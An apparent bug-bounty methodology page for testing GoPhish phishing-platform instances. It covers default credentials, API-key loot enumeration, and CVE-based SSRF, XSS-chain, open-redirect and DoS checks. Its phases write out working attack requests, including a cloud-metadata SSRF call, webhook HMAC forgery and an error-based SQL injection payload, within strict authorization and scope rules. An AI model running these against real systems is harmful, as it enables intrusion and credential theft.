---
technology: "GoPhish"
kind: bug-bounty-methodology
audience: ai-agent
version: 1.1
source: "corpus-grounded (command-context gate, internal coverage ledger) + upstream-verified: GoPhish official docs — Getting Started (default admin/gophish through v0.10.1; temporary log-printed admin password and forced reset after; admin server https://127.0.0.1:3333 default bind; phishing server 0.0.0.0:80; GOPHISH_INITIAL_ADMIN_PASSWORD) and Webhooks (X-Gophish-Signature: sha256= HMAC-SHA256 over the raw JSON body with the endpoint secret; event vocabulary) + webhook/webhook.go source (SignatureHeader/Sha256Prefix, hmac over json.Marshal payload), 2026-11-12"
provenance: "corpus-grounded: 4 contributing writeups (internal coverage ledger, gate documented in header); upstream CVEs verified against primary sources during enrichment; basis of this page summarized from the unit ledger. Enrichment 2026-12-02 (expand to FastAPI standard): added triage table, authenticated in-product vulnerability phase, VULNERABLE/SECURE code pairs (webhook receiver, downstream sink, operator config), scope/noise discipline, verified CVE quick table, coverage closeout, and References. Primary sources consulted: GoPhish docs (docs.getgophish.com api-documentation, getgophish.com), Rapid7/VulnCheck/NVD for CVE-2026-107273 (SSRF via POST /api/import/site), GitLab advisory + GHSA-42jc-v69j-g38f for CVE-2026-39904 (attachment zip-bomb DoS), NVD + GHSA-9f8m-9547-2gqm + gophish#9366 for CVE-2025-70963 (API key in admin DOM), OSV GHSA-rv83-h68q-c4wq for CVE-2024-55196 (cleartext IMAP/SMTP creds), OSV for CVE-2024-2211 (admin-panel stored XSS) and CVE-2022-45004 (landing-page XSS), GitLab advisory for CVE-2022-25295 (open redirect via next param), NVD for CVE-2020-24710, usd-2020-0049 (herolab.usd.de). No CVE older than ~1 year expanded beyond one line."
last-refresh: 2026-12-02
---

Companion page: [[gophish|GoPhish overview]] — what the platform is and where you will meet it. Tool notes live in the tools vault; Appendix A names tools in prose.

# GoPhish bug bounty methodology

**Scope:** GoPhish instances as targets (exposed admin console, API key abuse, the authenticated in-product vulnerability surface, webhook/integration abuse) and as operator-side infrastructure whose defaults you must not fumble. **Out of scope:** phishing technique itself and mail-delivery infrastructure (belongs to the mail units), generic SQL injection in third-party products that merely received webhook JSON — the GoPhish finding is the signature/secret path that got you there.

**Authorization:** an instance you can log into holds real people's credentials and target lists. Read to establish impact, never export harvested data, and treat red-team infrastructure findings as high-urgency disclosures (their compromise burns an active operation).

## Where the money is (triage priority)

GoPhish has no privilege gradient worth speaking of once you are inside, so the triage below is ordered by *how you got in* and *what a single finding discloses*, not by CVSS. Phase 1 fingerprints; Phases 2–3 are the access-and-loot core; Phase 4 is the authenticated in-product surface (reachable by a *low-privileged* user, no admin needed); Phases 5–6 cover integration abuse and your own opsec.

| Priority | Class | Typical GoPhish shape | Typical severity |
|---|---|---|---|
| 1 | Admin console takeover | Exposed `:3333` HTTPS + documented default `admin`/`gophish` (≤ 0.10.1) or weak operator reset | Critical |
| 2 | API key = full admin | Key from settings page, operator notes, CI, or the admin DOM (CVE-2025-70963) → `/api/` is total disclosure | Critical |
| 3 | Total loot on access | Templates (vhosts), sending profiles (SMTP creds), groups (targets), landing pages (harvested creds) | High–Critical |
| 4 | Cleartext stored credentials | IMAP/SMTP passwords stored and served in cleartext (CVE-2024-55196) | High |
| 5 | Webhook signature forgery | HMAC secret duplicated into the receiver's exported workflow → forge events into a downstream sink | High |
| 6 | SSRF via Import Site | Low-priv `POST /api/import/site` reaches loopback/cloud-metadata/private hosts (CVE-2026-107273) | Medium–High |
| 7 | Stored XSS → key theft | Admin-panel stored XSS (CVE-2024-2211) in a page that renders the API key (CVE-2025-70963) | High (chained) |
| 8 | Authenticated DoS | Attachment zip-bomb (CVE-2026-39904); unpatched in the current release line | Medium |
| 9 | Open redirect | `next=` leading-backslash bypass on old builds (CVE-2022-25295, fixed 0.12.0) | Low–Medium |
| 10 | Version/exposure recon | Working default pair, missing reset flow, admin port off loopback = finding in itself | Low–Info |

Field reality worth stating up front: **the current GoPhish release line (0.12.1) ships with multiple unpatched advisories** (the 2024–2026 rows above list "no fixed release"). GoPhish releases are infrequent, so "fully patched" often still means vulnerable — fingerprint the version, then read the table, and do not assume the latest tag closes these.

## Decision tree (one screen)

1. High HTTPS port with self-signed cert + GoPhish login → Phase 2 (credential eras).
2. Admin session or API key → Phase 3 (structured loot; templates first — they map infrastructure) **and** Phase 4 (in-product vulns).
3. Only a low-privileged user account (not full admin) → Phase 4 — SSRF via Import Site, attachment DoS, and stored-XSS→API-key theft do **not** require admin.
4. Wiki/docs/automation surface mentions webhooks → Phase 5 (find the exported workflow; extract secret).
5. Secret in hand → Phase 5 (forge signature; probe downstream sinks with the event vocabulary).
6. Nothing exposed → Phase 6 (operator-side posture of your own instance).

## Scope and noise discipline (what NOT to do at volume)

GoPhish targets are infrastructure holding *other people's* real credentials and target lists, so the discipline is stricter than a generic web app:

- **Never export harvested credentials or target lists.** Prove access with one redacted row / one screenshot; the loot is the *report*, not a dump.
- **Do not launch or complete live campaigns, or send mail.** Creating or starting a campaign sends real phishing email to real people. Read existing campaigns; do not create new ones.
- **Do not trigger the attachment DoS (CVE-2026-39904) against a live instance** — it exhausts memory and kills the process. Report it by version match, not by demonstration.
- **SSRF and open-redirect probes are single-request.** One `import/site` call at an internal canary, not a port sweep of the internal range, unless explicitly authorized.
- **No login flooding.** The default-credential test is a handful of tries, not a brute-force run.
- **Webhook forgery is one signed probe.** Prove the signature passes; do not pump payloads into the downstream automation.

## Phase 1 — Fingerprint the instance

**Preconditions:** network reach to the target; authorization to port-scan the host.

- Wide TCP scan; GoPhish admin consoles sit on nonstandard HTTPS ports — cleartext HTTP to the port returns an opaque response while the TLS handshake serves a GoPhish certificate; port scanners with service detection name it outright.

```bash
# Service detection names the TLS listener and dumps the cert
nmap -Pn -sV -p 3333,80,443,8080,8443 198.51.100.20
# -> 3333/tcp open  ssl/http  (self-signed cert, often CN tied to the host/org)

# The cleartext-to-TLS tell: GoPhish is a Go net/http server, so a plaintext
# request to the TLS port returns Go's fixed 400 string — a strong stack fingerprint
curl -s http://198.51.100.20:3333/
# -> Client sent an HTTP request to an HTTPS server.
```

- Fetch `https://198.51.100.20:PORT/` (accept the self-signed cert): the login page is distinctive, and static asset paths (`/api/`, `/static/js/...app...`, `/login`) confirm platform and rough version.

```bash
curl -sk https://198.51.100.20:3333/login | grep -iE '<title>|csrf|gophish'
# -> <title>Gophish - Login</title> ... plus a gorilla/csrf hidden token in the form
```

The login form carries a `gorilla/csrf` token, so any scripted login must GET `/login` first and echo the token back — note it, because it also tells you the admin UI enforces CSRF (the API, keyed, does not).

- Check both listeners: the phishing server (port 80 by default) exposes landing pages with tracking parameters (`?rid=...`) — evidence of live campaigns; the admin listener on 3333 is loopback unless deliberately rebound.

```bash
# Phishing server — a landing page or a bare 404; a ?rid= round-trip = live campaign
curl -s -o /dev/null -w '%{http_code}\n' 'http://198.51.100.20/?rid=test'
```

**Decision point:** admin console reachable from off-host at all ⇒ an operator rebound the listener in `config.json` (default is loopback); that customization is itself worth recording and tells you a reverse proxy or TLS cert in front may be in play.

**Evidence to capture:** the nmap service line + cert CN, the Go `400` string, the `<title>Gophish - Login</title>` response, and which listeners answer. These are your platform-confirmation baseline; everything downstream diffs against the login/404 responses.

## Phase 2 — Credential eras and access

**Preconditions:** a reachable admin console (Phase 1) or a stray API key.

```text
admin : gophish          # documented default through v0.10.1 — always try first
# newer releases: one-time password printed in server logs at first start,
# forced reset on first login; operators "reset" to weak org-themed passwords
```

- Version cues: forced password-change flow = post-0.10.1; absent flow + default pair works = old build (report the version as a finding in itself).
- No login? The API accepts the key alone: keys appear in operator notes, CI scripts, and browser history — `Authorization: <key>` against `/api/campaigns/` is the probe.

The API key is a long-lived 64-hex-char token (settings page). GoPhish accepts it two ways — the `Authorization` header or an `?api_key=` query parameter — and **the key equals full admin**, there is no reduced-scope key. The no-key response is the confirm:

```bash
# No key -> JSON refusal; valid key -> a JSON array of campaigns (full admin reached)
curl -sk https://198.51.100.20:3333/api/campaigns/
# -> {"message":"API Key not set","success":false,"data":null}   (HTTP 401)
curl -sk https://198.51.100.20:3333/api/campaigns/ -H 'Authorization: <key>'
# -> [ { "id":1, "name":"...", ... } ]   (200 = you are admin-equivalent)
```

**Role note (0.11+):** GoPhish has a minimal RBAC — an `admin` role and a `user` role, gated by a `ModifySystem` permission for user management. This matters for Phase 4: a *low-privileged* user account (not admin) still reaches the Import-Site SSRF and the attachment DoS, and a stored-XSS payload authored by a low-priv user executes in an admin's browser. A user-role credential is not a dead end.

- With any shell on the host: `config.json` (listener bindings, contact address), the SQLite store (`gophish.db` — templates, users, keys), and server logs (temp admin password lines) are the loot files.

**Decision point:** working default pair with no reset flow ⇒ pre-0.10.1 build, report the stale version; reset flow present but a weak org-themed password works ⇒ operator-reset era, report the weak-credential practice. **Evidence:** the exact credential era that worked, the `/api/campaigns/` 200 proving admin reach (redact the key), and the version signal — never the key value itself in the report body.

## Phase 3 — Structured loot (the impact paragraph)

**Preconditions:** an admin session or API key (Phase 2). Priority order, each read straight from the UI or API:

1. **Email templates** — sender addresses, links, landing URLs: build the vhost/hostname list, add to hosts file, re-enumerate (harvesting clones of real sites, additional admin panels).
2. **Sending profiles** — SMTP host, port, username, and stored credentials: valid mail relay for the org (pivot to the SMTP unit's methodology). GoPhish stores and serves these SMTP passwords — and the IMAP monitoring passwords — **in cleartext** (CVE-2024-55196, ≤ 0.12.1, no fix): `GET /api/smtp/` returns them to any admin-equivalent caller, and the SQLite store holds them unencrypted.
3. **Users & groups** — target lists: scope of the operation, valid account-name formats.
4. **Landing pages + campaign results** — harvested credential pairs: impact proven, but do not exfiltrate; screenshot one redacted row.

```bash
curl -sk https://198.51.100.20:3333/api/templates/       -H 'Authorization: <key>' | jq '.[].name'
curl -sk https://198.51.100.20:3333/api/smtp/            -H 'Authorization: <key>' | jq '.[] | {name,host,username}'
curl -sk https://198.51.100.20:3333/api/groups/          -H 'Authorization: <key>' | jq '.[].name'
curl -sk https://198.51.100.20:3333/api/campaigns/       -H 'Authorization: <key>' | jq '.[] | {id,name,status}'
```

**Evidence to capture:** one redacted example per category (a template sender line, an SMTP host+username with the password redacted, a group name and member count, one campaign result row with the credential redacted). The impact paragraph writes itself: "an admin session on this instance discloses the live phishing infrastructure (N vhosts), the org's real SMTP relay credentials, the target list (N recipients), and harvested credential pairs." Note whether the SMTP/IMAP passwords came back in cleartext (CVE-2024-55196) — that is a distinct finding on top of the access.

## Phase 4 — In-product vulnerabilities (authenticated attack surface)

**Preconditions:** any authenticated account — **including a low-privileged user** — on an instance in the 0.11.0–0.12.1 range (i.e. the current release line). These are the techniques that turn a weak foothold into impact, and every one is unpatched in the latest shipping GoPhish. Single-request discipline applies throughout.

### 4.1 SSRF via Import Site (CVE-2026-107273)

The admin UI's "Import Site" feature fetches an operator-supplied URL server-side and clones it for a landing page. The fetcher's dialer deny-list does not block internal destinations, so a low-privileged authenticated user can make the server request loopback, link-local, and private-range hosts, with the response (or its error) echoed back — an SSRF with a built-in read primitive for internal enumeration.

```bash
# One request at an internal canary / cloud metadata — not a port sweep
curl -sk https://198.51.100.20:3333/api/import/site \
  -H 'Authorization: <key>' -H 'Content-Type: application/json' \
  -d '{"url":"http://169.254.169.254/latest/meta-data/","include_resources":false}'
# -> {"html":"..."}  body carrying the internal response = SSRF confirmed
```

Point it at a single in-scope internal address or a collaborator canary. The returned `html` field (or a distinguishable error/timing for a closed vs. open internal port) is the proof. **Do not** iterate the internal range — one canary demonstrates it. Severity is Medium–High depending on what the internal surface exposes (cloud metadata → credentials is the high end).

### 4.2 Stored XSS chained to API-key theft (CVE-2024-2211 + CVE-2025-70963)

Two separate advisories compose into a full-admin takeover from a low-privileged account:

- **CVE-2024-2211** — stored XSS in the admin panel (payload stored via the campaign menu, triggered when the entry is rendered/removed). A low-priv user authors the payload; it executes in an *admin's* browser.
- **CVE-2025-70963** (CVSS 7.6) — the admin dashboard renders each user's long-lived API key directly into the page HTML/JavaScript on every login.

Chain them: a stored XSS running in an admin session reads the API key straight out of the DOM and exfiltrates it. The key is full admin, so this escalates a user-role foothold (or any reflected injection into an admin view) to total instance control.

```text
# PoC payload — prove execution only; do NOT exfiltrate another user's key beyond the PoC
<img src=x onerror="/* benign marker */ alert(document.domain)">
```

**Evidence:** a screenshot of the benign marker firing in the admin context, plus a pointer to where the API key appears in the admin page source (quote the surrounding HTML/JS with the key value redacted). Report the two CVEs as a chain — the XSS alone is Medium, the chain is High.

### 4.3 Authenticated attachment DoS (CVE-2026-39904) — by version, not by demonstration

GoPhish's `ApplyTemplate()` (`models/attachment.go`) processes Office-document email-template attachments as ZIP archives and reads each entry with no uncompressed-size limit, so a zip-bomb attachment expands to gigabytes and the OS kills the process. A `user`-role account suffices. **This is report-by-version-match only** — triggering it takes the instance down. Confirm the version from Phase 1/2, cite the advisory, and recommend the fix (size-bounded reads); never upload the bomb to a live target.

### 4.4 Open redirect on old builds (CVE-2022-25295)

Fixed in 0.12.0, so this is an old-instance check: the `next` parameter is parsed with `url.Parse()` and a value beginning with multiple backslashes (`\\\\\\example.com`) redirects off-site.

```bash
curl -skI 'https://198.51.100.20:3333/login?next=\\\\\\example.com' | grep -i location
# -> Location: http://example.com   on < 0.12.0 = open redirect
```

Low severity on its own; useful as a phishing-of-the-phishers primitive or to confirm a stale build.

## Phase 5 — Webhook signature forgery into downstream automation

**Preconditions:** a webhook integration exists (noted in docs/wiki/automation) and you can obtain its exported configuration.

Webhook recipients verify `X-Gophish-Signature: sha256=<hex>` = HMAC-SHA256 over the exact raw JSON body under the endpoint secret. The secret is stored on both ends — and receiver-side it lives inside the automation workflow's definition, which is exactly the artifact teams export, attach to tickets, or host on internal wikis ("live execution history" downloads included).

```text
# 1. obtain the workflow export (wiki attachment, /webhook/<uuid> docs page, API)
#    secret appears in the HMAC node:  "secret": "..."
# 2. craft the event; compute the signature over the RAW body bytes:
printf '%s' '{"campaign_id":1,"email":"probe@example.com","message":"Clicked Link"}' \
  | openssl dgst -sha256 -hmac "<SECRET>"        # -> compare to header form sha256=<hex>
# 3. POST to the webhook endpoint with x-gophish-signature: sha256=<hex>
```

- Downstream sinks to probe once signatures pass: workflow nodes that `executeQuery` against a database (template-interpolated fields like `email` are classic error-based SQL injection — `updatexml`/`extractvalue` error oracles return data in the response), and nodes that write files or invoke commands.
- Error-based extraction pattern (error text echoed back by the workflow's debug node):

```json
{"campaign_id": 1, "message": "Clicked Link",
 "email": "\" OR updatexml(1, concat(0x7e, (SELECT schema_name FROM information_schema.schemata LIMIT 1), 0x7e), 1)-- -"}
```

- The general rule to report: **a signed integration is an auth boundary whose key material is duplicated into every copy of the receiver's config** — the fix belongs on the integration, not the webhook.

### 5.1 Code pairs — the receiver side (where the fix lives)

The vulnerable patterns are in the *receiver's* code and config, so the remediation section should point at these:

```python
# VULNERABLE — secret ships inside the exported workflow definition, and the
# verify is a plain == (timing side channel on top of the duplicated secret)
import hmac, hashlib
def verify(body: bytes, header: str) -> bool:
    secret = "hardcoded-in-the-workflow-json"                 # travels with every export
    expected = hmac.new(secret.encode(), body, hashlib.sha256).hexdigest()
    return header == f"sha256={expected}"                     # == , not constant-time

# SECURE — secret from a secret store (never in the exported node), constant-time compare
import os
def verify(body: bytes, header: str) -> bool:
    secret = os.environ["GOPHISH_WEBHOOK_SECRET"]             # not in the workflow file
    sent = header.removeprefix("sha256=")
    expected = hmac.new(secret.encode(), body, hashlib.sha256).hexdigest()
    return hmac.compare_digest(sent, expected)
```

```python
# VULNERABLE — a webhook field interpolated into a downstream query (the 5. sink)
cur.execute(f"INSERT INTO events (email) VALUES ('{event['email']}')")

# SECURE — parameterized; the webhook value is data, never SQL
cur.execute("INSERT INTO events (email) VALUES (%s)", (event["email"],))
```

**Evidence:** the exported workflow JSON with the secret redacted, one forged request whose signature the receiver accepted (the `200`/processing response), and — if a downstream sink is injectable — one error-oracle response proving the field reaches SQL. One signed probe, not a run.

## Phase 6 — Operator-side posture (your own instance)

- Bind the admin listener to loopback or an operator VPN address; the default `config.json` ships loopback — do not "fix" reachability by binding all interfaces for engagement week.

```jsonc
// RISKY — admin server reachable from anywhere "just for this week"
"admin_server": { "listen_url": "0.0.0.0:3333", "use_tls": true }
// SAFER — loopback (the default) or a VPN address; front with an auth'd reverse proxy if remote
"admin_server": { "listen_url": "127.0.0.1:3333", "use_tls": true }
```

- Rotate the initial admin credential out of the log-printed era; set a contact address so your campaign mail is attributable; keep the API key out of scripts that end up in repos.
- Patch posture is a hard call here: the current release line (0.12.1) still carries CVE-2024-55196 (cleartext creds), CVE-2024-2211, CVE-2025-70963 (API key in DOM), CVE-2026-107273 (Import-Site SSRF), and CVE-2026-39904 (attachment DoS) with no upstream fix. Mitigate by deployment, not by upgrading: restrict who holds *any* account, keep the console off the public internet, and treat the API key as a crown-jewel secret because the DOM leaks it.
- Assume your instance is a target for the same chains: templates on a compromised instance hand the opposition your vhost list.

## Verified CVE quick table

Weighted to current-year, live-technique advisories. "No fix" means no patched release existed at enrichment (2026-12-02) — GoPhish releases are infrequent and 0.12.1 is the current line.

| Version(s) | CVE | Problem | Fixed |
|---|---|---|---|
| 0.11.0 – 0.12.1 | CVE-2026-107273 | SSRF via `POST /api/import/site`; low-priv auth reaches loopback/link-local/private hosts, error-based internal enumeration (CWE-918) | no fix |
| ≤ 0.12.1 | CVE-2026-39904 | DoS: crafted Office doc as template attachment; `ApplyTemplate()` reads zip entries with no size limit → memory exhaustion (User role, CWE-770) | no fix |
| ≤ 0.12.1 | CVE-2025-70963 | Long-lived API key rendered into admin dashboard HTML/JS → info disclosure; chains with XSS to key theft (CVSS 7.6) | no fix |
| ≤ 0.12.1 | CVE-2024-55196 | IMAP/SMTP passwords stored and served in cleartext in mail-server config (CWE-312, CVSS 7.5) | no fix |
| 0.12.1 | CVE-2024-2211 | Stored XSS in admin panel (payload via campaign menu) | no fix |
| ≤ 0.12.1 | CVE-2022-45004 | Stored XSS via a crafted landing page | 0.12.1 (per OSV; the "through 0.12.1" vs fix-at-0.12.1 records conflict — verify against the release) |
| < 0.12.0 | CVE-2022-25295 | Open redirect via `next` parameter (leading-backslash bypass) | 0.12.0 |
| < 0.11.0 | CVE-2020-24710 | Earlier Import-Site SSRF class | 0.11.0 |

Fingerprint the version first (Phase 1/2), then read the table: a 0.11.0–0.12.1 instance is simultaneously an SSRF, an attachment-DoS, a cleartext-cred, and an API-key-leak target, none of them patched. The pre-0.12.0 open redirect and the pre-0.11.0 SSRF are one-line context only (over a year old); the 2024–2026 rows are the live techniques.

## Coverage closeout — falsifiable claims

Frame coverage as claims you tried to *disprove*. For each, record method, payload, result, and the boundary you did not cross.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| The admin console is reachable off-host with a working credential | `:3333` is loopback-only, or every credential era (default pair, reset) fails |
| The API key alone reaches full admin | `/api/campaigns/` returns `API Key not set` / 401 for every key you found |
| A low-priv account can SSRF internal hosts via Import Site | `POST /api/import/site` to an internal canary is blocked or returns no internal content (patched / deny-listed) |
| SMTP/IMAP passwords come back in cleartext | mail-config reads return masked/absent secrets |
| A stored input executes in an admin's browser and can read the API key | admin views encode the payload, and the key is not present in the rendered DOM |
| A forged webhook signature is accepted downstream | the receiver rejects your `sha256=` (secret not in the export, or constant-time mismatch) |
| A webhook field reaches a downstream interpreter | no sink interpolates `email`/`message` into SQL/OS/template unescaped |

The claim you can rarely close from outside: whether the operator rotated the log-printed initial credential and where the API key has been copied. Name those as deployment requirements on the operator, not properties of the binary.

## Command quick reference

```text
nmap -Pn -sV -p 3333,80 198.51.100.20          # fingerprint listeners + cert
curl -s http://198.51.100.20:3333/             # Go TLS tell: "Client sent an HTTP request to an HTTPS server."
https://198.51.100.20:3333/                    # default admin listener (loopback bind unless rebound)
GET  /api/campaigns/  + Authorization: <key>   # API = full admin (also ?api_key=)
GET  /api/smtp/       + Authorization: <key>   # sending profiles incl. cleartext creds (CVE-2024-55196)
POST /api/import/site + Authorization: <key>   # Import-Site SSRF (CVE-2026-107273)
GET  /login?next=\\\\\\example.com             # open redirect on < 0.12.0 (CVE-2022-25295)
X-Gophish-Signature: sha256=<HMAC-SHA256(raw body, secret)>   # webhook forgery
openssl dgst -sha256 -hmac "<SECRET>"          # signature computation
```

## Appendix A — Tools in prose

Port discovery and service fingerprinting with nmap; TLS inspection and request crafting with curl or Burp Suite; HMAC recomputation with openssl or CyberChef; workflow-JSON parsing with jq; database error-oracle extraction by hand or with sqlmap once the signature gate is passed. The phishing stack itself — template authoring, payload delivery and tracking — is the platform's own documentation territory.

## References

- GoPhish documentation — API reference — https://docs.getgophish.com/api-documentation/
- GoPhish homepage / getting started — https://getgophish.com
- CVE-2026-107273 (Import-Site SSRF), Rapid7 — https://www.rapid7.com/db/vulnerabilities/cve-2026-107273/
- CVE-2026-107273, VulnCheck advisory — https://www.vulncheck.com/advisories/gophish-0.11.0-through-0.12.1-ssrf-via-post-api-import-site
- CVE-2026-39904 (attachment zip-bomb DoS), GitLab advisory (GHSA-42jc-v69j-g38f) — https://advisories.gitlab.com/golang/github.com/gophish/gophish/CVE-2026-39904/
- CVE-2025-70963 (API key in admin DOM), NVD — https://nvd.nist.gov/vuln/detail/CVE-2025-70963 (GHSA-9f8m-9547-2gqm; upstream gophish/gophish#9366)
- CVE-2024-55196 (cleartext IMAP/SMTP credentials), OSV (GHSA-rv83-h68q-c4wq) — https://osv.dev/vulnerability/GHSA-rv83-h68q-c4wq
- CVE-2024-2211 (admin-panel stored XSS), OSV — https://osv.dev/vulnerability/CVE-2024-2211
- CVE-2022-45004 (landing-page XSS), OSV — https://osv.dev/vulnerability/CVE-2022-45004
- CVE-2022-25295 (open redirect via `next`), GitLab advisory — https://advisories.gitlab.com/golang/github.com/gophish/gophish/CVE-2022-25295/
- CVE-2020-24710 (earlier Import-Site SSRF), NVD — https://nvd.nist.gov/vuln/detail/CVE-2020-24710
- usd-2020-0049, GoPhish v0.10.1 landing-page XSS — https://herolab.usd.de/?p=15326
